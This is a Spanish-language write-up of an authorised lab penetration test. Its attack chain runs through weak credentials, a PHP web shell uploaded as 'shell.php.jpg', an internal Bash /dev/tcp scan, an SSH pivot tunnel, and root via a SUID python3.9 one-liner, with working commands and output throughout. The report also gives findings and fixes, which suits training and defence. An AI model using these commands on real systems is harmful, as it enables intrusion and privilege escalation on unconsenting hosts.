# Auditoría de Seguridad Ofensiva
## Laboratorio JUMPING — Pivoting DMZ → Red Interna

![Portada](shots/01_recon_nmap.png)

| Campo | Valor |
|---|---|
| **Laboratorio** | Whoami-Labs — JUMPING |
| **Objetivo externo** | `172.20.0.2:8080` |
| **Objetivo interno** | `172.21.0.2:22` |
| **Fecha de auditoría** | 03 de diciembre de 2026 |
| **Autor** | chifay |
| **Tipo de análisis** | 100 % blackbox |
| **Estación de auditoría** | Kali Linux 2026.4 (`172.20.0.1`) |
| **Clasificación** | Público — Laboratorio |
| **Resultado** | Compromiso total de los dos hosts |

---

## 1. Resumen ejecutivo

> **Nota de publicación:** esta es la versión pública y sanitizada del informe. Las contraseñas, credenciales y el contenido de las flags se muestran como `[REDACTADO]`; en las capturas, esas mismas cadenas aparecen difuminadas.
>
> **Aviso:** este laboratorio se ejecutó en un entorno aislado y con autorización expresa. La técnica descrita tiene fines educativos y no debe utilizarse contra sistemas sin permiso.

La auditoría del laboratorio **JUMPING** permitió comprometer completamente las dos máquinas del escenario. El acceso inicial se obtuvo en el portal corporativo de **NexCorp Systems** (`172.20.0.2:8080`) mediante credenciales débiles y hardcodeadas (`admin:[REDACTADO]`). Una vez autenticado, el módulo de documentos permitía subir archivos; la validación solo comprobaba la última extensión del nombre y el directorio `/uploads` tenía un `SetHandler application/x-httpd-php` mal configurado. Subiendo `shell.php.jpg` se obtuvo ejecución remota de comandos como `www-data`.

Desde `nexcorp-web` se identificó una segunda interfaz de red (`172.21.0.3/24`) y se mapeó la red interna `172.21.0.0/24` sin herramientas de escaneo instaladas, usando `ping` y redirecciones `/dev/tcp` de Bash. El escaneo reveló el host **nexcorp-db** (`172.21.0.2`) con SSH abierto. En el primer host se encontró `/opt/db_backup.sh`, un script legible por cualquier usuario que contenía las credenciales `dbadmin:[REDACTADO]`.

Con esas credenciales se estableció un túnel SSH desde el host comprometido (`172.20.0.2:2222` → `172.21.0.2:22`) y se accedió a `nexcorp-db`. La escalada local se consiguió abusando del bit SUID del binario `/usr/bin/python3.9`, que permitió obtener una shell con UID 0 y leer `/root/flag.txt`.

**Riesgo global: Crítico (9.8/10 aproximado).** La cadena explotada demuestra cómo una aplicación web con controles débiles puede servir de puente hacia una red interna que debería estar aislada.

### Flags obtenidas

| Host | Ruta | Flag |
|---|---|---|
| nexcorp-web | `/opt/flag1.txt` | `JUMPING{REDACTED}` |
| nexcorp-db | `/root/flag.txt` | `JUMPING{REDACTED}` |

---

## 2. Alcance y metodología

### 2.1 Alcance

- Host expuesto: `172.20.0.2` (DMZ), puerto `8080/tcp`.
- Red interna descubierta: `172.21.0.0/24`.
- Host interno: `172.21.0.2` (SSH).
- No se utilizó información previa del despliegue, credenciales, código fuente ni configuración de los contenedores. El análisis comenzó únicamente con la IP objetivo.

> **Nota de laboratorio:** la estación Kali es a su vez el host Docker del laboratorio y posee una interfaz puente en `172.21.0.1`. Para respetar el escenario de pivoting, el acceso a `172.21.0.2` se realizó exclusivamente a través del host comprometido (`172.20.0.2:2222`); no se utilizó la ruta directa.

### 2.2 Metodología

Se siguió una metodología de pentesting web y de red:

1. **Reconocimiento:** `nmap`, `whatweb`, revisión de cabeceras HTTP.
2. **Enumeración web:** directorios, páginas, formularios y parámetros.
3. **Acceso:** prueba de credenciales por defecto/débiles.
4. **Explotación:** subida de archivos y ejecución de código PHP.
5. **Post-explotación:** reconocimiento local, interfaces, rutas, búsqueda de credenciales.
6. **Movimiento lateral:** mapeo de la red interna y túnel SSH.
7. **Escalada de privilegios:** auditoría de SUID y abuso de `python3.9`.
8. **Documentación:** capturas de terminal real y extracción de evidencias.

### 2.3 Herramientas utilizadas

`nmap 7.991`, `whatweb`, `curl`, `feroxbuster`, `ffuf`, `nc`, `ssh`, `sshpass`, `bash`, `python3.9`.

---

## 3. Cadena de ataque

```
┌─────────────────────────────┐
│ Kali Linux                  │
│ 172.20.0.1                  │
└──────────────┬──────────────┘
               │ HTTP 8080
               ▼
┌─────────────────────────────┐
│ nexcorp-web                 │
│ 172.20.0.2 / 172.21.0.3     │
│ - Credenciales débiles      │
│ - Upload .php.jpg           │
│ - RCE www-data              │
│ - /opt/db_backup.sh         │
└──────────────┬──────────────┘
               │ SSH -L 0.0.0.0:2222 → 172.21.0.2:22
               ▼
┌─────────────────────────────┐
│ nexcorp-db                  │
│ 172.21.0.2                  │
│ - SSH dbadmin               │
│ - SUID /usr/bin/python3.9   │
│ - root → /root/flag.txt     │
└─────────────────────────────┘
```

La clave del escenario es que el segundo host no es accesible directamente desde la estación atacante: el tráfico hacia `172.21.0.2` se hace pasar por el primer host comprometido mediante un reenvío de puertos SSH.

---

## 4. Fase 1 — Reconocimiento

### 4.1 Escaneo de puertos

Se realizó un escaneo completo de los 65535 puertos TCP sobre `172.20.0.2`:

```bash
nmap -Pn -n -p- --min-rate 2000 172.20.0.2
nmap -Pn -n -sV -p8080 172.20.0.2
```

Resultado relevante:

```text
PORT     STATE SERVICE VERSION
8080/tcp open  http    Apache httpd 2.4.66 ((Debian))
```

Solo el puerto `8080/tcp` estaba expuesto. El servicio se identificó como **Apache httpd 2.4.66 (Debian)**.

![Reconocimiento inicial con nmap](shots/01_recon_nmap.png)

### 4.2 Fingerprinting web

```bash
whatweb -a 3 http://172.20.0.2:8080/
curl -sI http://172.20.0.2:8080/
```

Hallazgos:

- Aplicación PHP con cookie de sesión `PHPSESSID`.
- Título `NexCorp Systems` y portal de empleados.
- Correo de contacto `soporte@nexcorp.local`.
- Servidor Apache 2.4.66 sobre Debian.
- Formulario de login en `/?page=login` con campos `username` y `password`.

![Fingerprinting web](shots/02_web_fingerprint.png)

### 4.3 Enumeración de contenido

La enumeración de directorios identificó, entre otros:

- `/uploads/` — directorio de documentos (listado HTTP 403, pero accesible para archivos concretos).
- `/?page=login` — formulario de acceso.
- `/?page=dashboard`, `/?page=empleados`, `/?page=proyectos`, `/?page=upload` — páginas privadas tras autenticación.

La aplicación no exponía `robots.txt`, `.git`, `phpinfo.php` ni copias de respaldo.

---

## 5. Fase 2 — Acceso al portal

### 5.1 Credenciales débiles

El formulario de login no aplicaba bloqueo por intentos fallidos ni exigía segundo factor. Probando credenciales comunes se obtuvo acceso con:

```text
admin : [REDACTADO]
```

Petición de validación:

```bash
curl -s -i -c /tmp/cj \
  -d 'action=login&username=admin&password=[REDACTADO]' \
  http://172.20.0.2:8080/
```

Respuesta:

```text
HTTP/1.1 302 Found
Location: /?page=dashboard
```

El panel privado mostraba `Bienvenido, admin` y el menú de administración.

![Acceso con credenciales débiles](shots/03_login_weak.png)

### 5.2 Credenciales hardcodeadas

Tras obtener ejecución remota se revisó el código de la aplicación y se confirmó que las credenciales estaban hardcodeadas en `/var/www/html/index.php`:

```php
$USERS = [
    "admin"   => "[REDACTADO]",
    "nexcorp" => "[REDACTADO]"
];
```

Esto explica la facilidad del acceso y constituye un riesgo crítico si el código se filtra o se reutiliza en otros entornos.

![Credenciales hardcodeadas en index.php](shots/03b_hardcoded_creds.png)

---

## 6. Fase 3 — Ejecución remota de comandos (RCE)

### 6.1 El módulo de subida

El módulo `/?page=upload` permitía subir documentos con extensiones `jpg`, `jpeg`, `png`, `gif` y `pdf`. El código validaba únicamente la **última extensión** del nombre original:

```php
$nombre = $_FILES['archivo']['name'];
$ext    = strtolower(pathinfo($nombre, PATHINFO_EXTENSION));
$permitidas = ['jpg','jpeg','png','gif','pdf'];
$destino = '/var/www/html/uploads/' . basename($nombre);
if (in_array($ext, $permitidas)) {
    move_uploaded_file($_FILES['archivo']['tmp_name'], $destino);
}
```

No se validaba el contenido real, el MIME tipo `finfo`, la extensión compuesta ni se renombraba el archivo. Además, el nombre original se conservaba.

![Código de validación de subida](shots/04c_upload_code.png)

### 6.2 La causa raíz: `SetHandler` en `/uploads`

La configuración de Apache incluía:

```apache
<Directory /var/www/html/uploads>
    Options Indexes FollowSymLinks
    AllowOverride All
    Require all granted
    SetHandler application/x-httpd-php
</Directory>
```

El `SetHandler application/x-httpd-php` se aplicaba a **todos** los archivos del directorio, independientemente de su extensión. Por tanto, un archivo llamado `shell.php.jpg` se ejecutaba como PHP.

![Configuración Apache de /uploads](shots/04b_apache_misconfig.png)

### 6.3 Explotación

Se creó un archivo PHP con ejecución de comandos y se subió con una extensión permitida al final:

```bash
printf '<?php system($_GET["c"]); ?>' > /tmp/shell.php

curl -s -b /tmp/cj \
  -F 'action=upload' \
  -F 'archivo=@/tmp/shell.php;filename=shell.php.jpg;type=image/png' \
  'http://172.20.0.2:8080/?page=upload'
```

Respuesta:

```text
Archivo subido: /uploads/shell.php.jpg
```

Verificación de ejecución:

```bash
curl -s 'http://172.20.0.2:8080/uploads/shell.php.jpg?c=id'
```

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

![Subida del webshell y ejecución como www-data](shots/04_upload_rce.png)

Con esto se obtuvo ejecución de comandos como el usuario del servidor web (`www-data`), sin necesidad de un exploit de memoria ni de un fallo del sistema operativo.

---

## 7. Fase 4 — Post-explotación del primer host

### 7.1 Contexto y doble interfaz

Se estableció una reverse shell hacia la estación de auditoría y se enumeró el host:

```bash
id; hostname; ip -brief addr; ip route
```

Resultado:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
nexcorp-web
eth0@if6   UP   172.20.0.2/24
eth1@if8   UP   172.21.0.3/24
default via 172.20.0.1 dev eth0
172.20.0.0/24 dev eth0 ...
172.21.0.0/24 dev eth1 ...
```

La segunda interfaz (`eth1`, `172.21.0.3/24`) reveló la red interna. Este es el punto de partida del pivoting.

![Reverse shell y doble interfaz](shots/05_rce_dual_iface.png)

### 7.2 Mapeo de la red interna sin herramientas

El host no tenía `nmap`, `fping` ni otras herramientas de escaneo. Se utilizaron recursos nativos de Bash:

**Barrido de hosts con `ping` en paralelo:**

```bash
seq 1 254 | xargs -P 50 -I{} sh -c \
  'ping -c1 -W1 172.21.0.{} >/dev/null 2>&1 && echo "172.21.0.{} UP"' \
  | sort -t. -k4 -n
```

Resultado:

```text
172.21.0.2 UP
172.21.0.3 UP
```

**Escaneo de puertos con `/dev/tcp`:**

```bash
IP=172.21.0.2
for p in 22 80 443 8080; do
  timeout 1 bash -c "echo >/dev/tcp/$IP/$p" 2>/dev/null \
    && echo "$IP:$p OPEN"
done
```

Resultado:

```text
172.21.0.2:22 OPEN
```

![Mapeo de la red interna sin herramientas](shots/06_internal_scan.png)

### 7.3 Descubrimiento de credenciales

En `/opt` se encontraba un script de backup legible por cualquier usuario:

```bash
cat /opt/db_backup.sh
```

Contenido relevante:

```bash
DB_HOST="172.21.0.2"
DB_USER="dbadmin"
DB_PASS="[REDACTADO]"
SSH_USER="dbadmin"
SSH_PASS="[REDACTADO]"
```

El script además invocaba `sshpass` para conectarse por SSH al host de base de datos. Las mismas credenciales servían para SSH y para la base de datos, lo que constituye una reutilización de credenciales crítica.

También se encontró la primera flag:

```bash
cat /opt/flag1.txt
```

```text
JUMPING{REDACTED}
```

![Credenciales del backup y flag 1](shots/07_loot_flag1.png)

---

## 8. Fase 5 — Pivoting hacia la red interna

### 8.1 Túnel SSH desde el host comprometido

Como `nexcorp-web` tenía cliente SSH y las credenciales de `dbadmin`, se creó un reenvío de puertos local:

```bash
SSH_ASKPASS=/tmp/ap.sh SSH_ASKPASS_REQUIRE=force \
setsid -f ssh -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null \
  -o PreferredAuthentications=password \
  -o PubkeyAuthentication=no \
  -N -L 0.0.0.0:2222:127.0.0.1:22 \
  dbadmin@172.21.0.2
```

Verificación del listener:

```bash
ss -lntp | grep 2222
```

```text
LISTEN 0 128 0.0.0.0:2222 0.0.0.0:* users:(("ssh",pid=2591,fd=4))
```

El puerto `2222` del host DMZ quedó conectado al puerto `22` del host interno. La estación Kali ya no necesitaba hablar directamente con `172.21.0.2`: todo el tráfico pasaba por `172.20.0.2`.

![Túnel SSH desde nexcorp-web](shots/08_pivot_tunnel.png)

### 8.2 Acceso al host interno

Desde Kali se comprobó el puerto y se inició sesión a través del túnel:

```bash
nc -zv -n -w2 172.20.0.2 2222

sshpass -p '[REDACTADO]' ssh \
  -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null \
  -p 2222 dbadmin@172.20.0.2 \
  'id; hostname; hostname -I'
```

Resultado:

```text
(UNKNOWN) [172.20.0.2] 2222 (?) open
uid=1000(dbadmin) gid=1000(dbadmin) groups=1000(dbadmin)
nexcorp-db
172.21.0.2
```

La sesión SSH terminó en `nexcorp-db`, confirmando el pivoting.

![Acceso a nexcorp-db a través del pivote](shots/09_pivot_access.png)

### 8.3 Identificación del servicio

El escaneo de servicio a través del puerto reenviado identificó OpenSSH:

```bash
nmap -Pn -n -sV -p2222 172.20.0.2
```

```text
2222/tcp open ssh OpenSSH 8.4p1 Debian 5+deb11u5 (protocol 2.0)
```

![Detección de OpenSSH a través del túnel](shots/09b_pivot_service.png)

---

## 9. Fase 6 — Host interno y escalada de privilegios

### 9.1 Enumeración de nexcorp-db

```bash
id; hostname; hostname -I
sudo -n -l
ls -l /usr/bin/python3.9
```

Resultado:

```text
uid=1000(dbadmin) gid=1000(dbadmin) groups=1000(dbadmin)
nexcorp-db
172.21.0.2
sudo: a password is required
-rwsr-xr-x 1 root root 5488120 Jan 25 2026 /usr/bin/python3.9
```

El binario `python3.9` tenía el bit **SUID** activado y pertenecía a `root`. Esto es anómalo: un intérprete de Python con SUID permite ejecutar código con los privilegios efectivos del propietario.

La configuración SSH permitía autenticación por contraseña:

```text
PermitRootLogin no
PasswordAuthentication yes
UsePAM yes
```

El usuario `dbadmin` no estaba en `sudoers`:

```text
[sudo] password for dbadmin: Sorry, user dbadmin may not run sudo on nexcorp-db.
```

![Enumeración de nexcorp-db y binario SUID](shots/10_host2_enum_suid.png)

![Configuración SSH y puerto 22](shots/10b_sshd_config.png)

![dbadmin no puede usar sudo](shots/10c_sudo_denied.png)

### 9.2 Abuso del SUID de Python

Se ejecutó Python con el binario SUID y se comprobó que el UID efectivo era 0:

```bash
python3.9 -c 'import os; print("UID/EUID:", os.getuid(), os.geteuid());
os.setuid(0); os.setgid(0); os.system("id; /bin/bash")'
```

Resultado:

```text
UID/EUID: 1000 0
uid=0(root) gid=0(root) groups=0(root),1000(dbadmin)
root@nexcorp-db:/home/dbadmin#
```

Desde la shell root se leyó la flag final:

```bash
cat /root/flag.txt
```

```text
JUMPING{REDACTED}
```

![Escalada a root y flag 2](shots/11_privesc_flag2.png)

---

## 10. Hallazgos y severidad

| ID | Hallazgo | Host | Severidad | CVSS 3.1 aprox. | Evidencia |
|---|---|---|---|---|---|
| H-01 | Credenciales débiles/hardcodeadas (`admin:[REDACTADO]`, `nexcorp:[REDACTADO]`) | nexcorp-web | Crítica | 9.8 | 03, 03b |
| H-02 | Subida de archivos sin validación de contenido + `SetHandler` PHP en `/uploads` → RCE | nexcorp-web | Crítica | 9.8 (encadenada) | 04, 04b, 04c |
| H-03 | Credenciales de SSH/DB en script world-readable `/opt/db_backup.sh` | nexcorp-web | Alta | 8.8 | 07 |
| H-04 | Reutilización de contraseña y autenticación SSH por contraseña | nexcorp-db | Alta | 8.1 | 09, 10b |
| H-05 | Binario `python3.9` con SUID root | nexcorp-db | Alta/Crítica | 7.8 | 10, 11 |
| H-06 | Divulgación de versiones y fingerprinting (Apache, PHP, OpenSSH) | ambos | Media | 5.3 | 01, 02, 09b |
| H-07 | Falta de segmentación/egress filtering desde la DMZ hacia SSH interno | red | Media | 6.5 | 06, 08 |
| H-08 | Ausencia de MFA, rate limiting y política de bloqueo en el login | nexcorp-web | Media | 5.3 | 03 |

### 10.1 Detalle de impacto

- **H-01** permite a un atacante entrar al panel sin explotar una vulnerabilidad técnica. Las credenciales están en el código, por lo que cualquier filtración del repositorio las expone.
- **H-02** convierte una funcionalidad de negocio (subida de documentos) en ejecución de código. La combinación de extensión compuesta (`shell.php.jpg`) y `SetHandler` demuestra que la validación por extensión no es suficiente.
- **H-03** entrega credenciales válidas de un host interno. Es el puente que convierte un compromiso web en un movimiento lateral.
- **H-04** permite autenticarse con la contraseña encontrada; además, el servicio SSH acepta contraseñas, lo que facilita ataques de fuerza bruta y reutilización.
- **H-05** permite pasar de `dbadmin` a `root` con una línea de Python. Un intérprete con SUID rompe por completo el modelo de privilegios.
- **H-06** facilita la selección de exploits y la planificación del ataque.
- **H-07** permitió que el host DMZ iniciara conexiones SSH hacia la red interna; un firewall de egreso lo habría bloqueado.
- **H-08** permitió probar credenciales sin fricción y sin alertas.

---

## 11. Recomendaciones

### 11.1 Prioridad inmediata (0–7 días)

1. **Eliminar credenciales hardcodeadas** de `index.php` y de cualquier otro código. Mover la autenticación a un proveedor de identidad o a una base de datos con hashes robustos (Argon2id/bcrypt).
2. **Rotar** las credenciales `admin`, `nexcorp` y `dbadmin`, y cualquier secreto presente en `/opt/db_backup.sh`.
3. **Deshabilitar la ejecución PHP en `/uploads`**: eliminar el `SetHandler application/x-httpd-php` y usar `php_admin_flag engine off` o servir los archivos desde un dominio/almacenamiento separado.
4. **Eliminar el SUID de `/usr/bin/python3.9`** (`chmod u-s`) y revisar todos los binarios SUID del host interno.
5. **Restringir permisos de `/opt/db_backup.sh`** a `root:root 600` y sustituir contraseñas por claves SSH con `command=` restringido o un gestor de secretos.

### 11.2 Prioridad alta (7–30 días)

6. **Validación de subidas en servidor:** comprobar MIME real con `finfo`, verificar dimensiones/estructura de imágenes, renombrar con UUID, almacenar fuera del webroot y aplicar cuotas.
7. **Deshabilitar funciones peligrosas en PHP** (`system`, `exec`, `shell_exec`, `passthru`, `popen`) y aplicar `open_basedir`.
8. **Endurecer SSH:** `PasswordAuthentication no`, solo claves, `AllowUsers`, `MaxAuthTries`, `Fail2ban`, y restringir el origen a la red de administración.
9. **Segmentación y firewall:** impedir que la DMZ inicie conexiones hacia SSH interno; permitir solo los flujos estrictamente necesarios. Implementar un jump host con MFA.
10. **MFA y rate limiting** en el portal, con bloqueo progresivo y alertas por intentos fallidos.

### 11.3 Prioridad media (30–90 días)

11. **Gestión de parches** de Apache, PHP y OpenSSH; ocultar versiones (`ServerTokens Prod`, `ServerSignature Off`).
12. **Monitoreo y detección:** alertas por archivos PHP en `/uploads`, conexiones salientes desde el servidor web, creación de túneles SSH y ejecución de binarios SUID.
13. **Principio de mínimo privilegio** para `www-data`: sin escritura en el webroot salvo en el directorio de subidas, y sin acceso a `/opt`.
14. **Revisión de código** y análisis estático (SAST) para detectar secretos, validaciones incompletas y funciones peligrosas.
15. **Pruebas de regresión de seguridad** tras los cambios y un nuevo pentest de validación.

---

## 12. Línea de tiempo

| Paso | Acción |
|---|---|
| 01 | Escaneo completo de puertos sobre `172.20.0.2` |
| 02 | Fingerprinting web y enumeración de páginas |
| 03 | Login con `admin:[REDACTADO]` |
| 04 | Subida de `shell.php.jpg` y RCE como `www-data` |
| 05 | Descubrimiento de `eth1` y red `172.21.0.0/24` |
| 06 | Barrido interno y detección de `172.21.0.2:22` |
| 07 | Lectura de `/opt/db_backup.sh` y flag 1 |
| 08 | Túnel SSH `2222 → 22` y acceso a `nexcorp-db` |
| 09 | Enumeración de `nexcorp-db` y detección del SUID |
| 10 | Escalada a root y lectura de flag 2 |
| 11 | Capturas finales y evidencias |

---

## 13. Evidencias y artefactos

### 13.1 Capturas de terminal

| Archivo | Descripción |
|---|---|
| `shots/01_recon_nmap.png` | Escaneo completo y detección de servicio |
| `shots/02_web_fingerprint.png` | whatweb, cabeceras y formulario de login |
| `shots/03_login_weak.png` | Login con credenciales débiles y panel |
| `shots/03b_hardcoded_creds.png` | Credenciales hardcodeadas en `index.php` |
| `shots/04_upload_rce.png` | Subida de `shell.php.jpg` y RCE |
| `shots/04b_apache_misconfig.png` | `SetHandler` PHP en `/uploads` |
| `shots/04c_upload_code.png` | Código de validación de subida |
| `shots/05_rce_dual_iface.png` | Reverse shell y doble interfaz |
| `shots/06_internal_scan.png` | Mapeo de la red interna sin herramientas |
| `shots/07_loot_flag1.png` | Credenciales del backup y flag 1 |
| `shots/08_pivot_tunnel.png` | Túnel SSH desde el host DMZ |
| `shots/09_pivot_access.png` | Acceso a `nexcorp-db` a través del pivote |
| `shots/09b_pivot_service.png` | OpenSSH detectado a través del túnel |
| `shots/10_host2_enum_suid.png` | Enumeración y SUID de Python |
| `shots/10b_sshd_config.png` | Configuración SSH del host interno |
| `shots/10c_sudo_denied.png` | `dbadmin` sin permisos sudo |
| `shots/11_privesc_flag2.png` | Escalada a root y flag 2 |

### 13.2 Archivos de evidencia

Esta versión pública incluye únicamente las capturas sanitizadas de `shots/`. Las salidas completas de `nmap`, `whatweb`, `curl`, el escaneo interno, el pivote y la escalada, junto con el código de la aplicación, el script de backup y la configuración original de Apache, se conservan en el paquete privado de la auditoría y no se publican porque contienen credenciales y flags sin redactar.

---

## 14. Limpieza

Al finalizar la auditoría se eliminaron los artefactos creados:

- Webshell `/var/www/html/uploads/shell.php.jpg` y archivo de prueba `informe.png`.
- Scripts temporales `/tmp/ap.sh`, `/tmp/tunnel.log` y `/tmp/r.sh` en `nexcorp-web`.
- Túnel SSH en el puerto `2222` y reverse shell hacia la estación de auditoría.
- Archivos temporales de la estación Kali (`/tmp/shell.php`, `/tmp/cj`, etc.).

No se modificó la configuración de `nexcorp-db`; el binario SUID ya estaba presente antes de la auditoría.

---

## 15. Conclusión

El laboratorio JUMPING demuestra una cadena de compromiso realista: una aplicación web con credenciales débiles y una subida de archivos mal protegida permite obtener una shell en la DMZ; desde allí, la ausencia de herramientas de escaneo no impide mapear la red interna con Bash, y un script de backup sobreexpuesto entrega las credenciales del siguiente salto. El pivote SSH y un binario SUID mal configurado completan el compromiso total.

La lección principal es que **la seguridad de la red interna depende de la seguridad del host de borde**. Medidas básicas — credenciales robustas, validación real de subidas, separación de secretos, mínimo privilegio y segmentación — habrían roto la cadena en varios puntos.

**Resultado final:** compromiso de `nexcorp-web` y `nexcorp-db`, con acceso root y obtención de las dos flags.

---

*Fin del informe.*
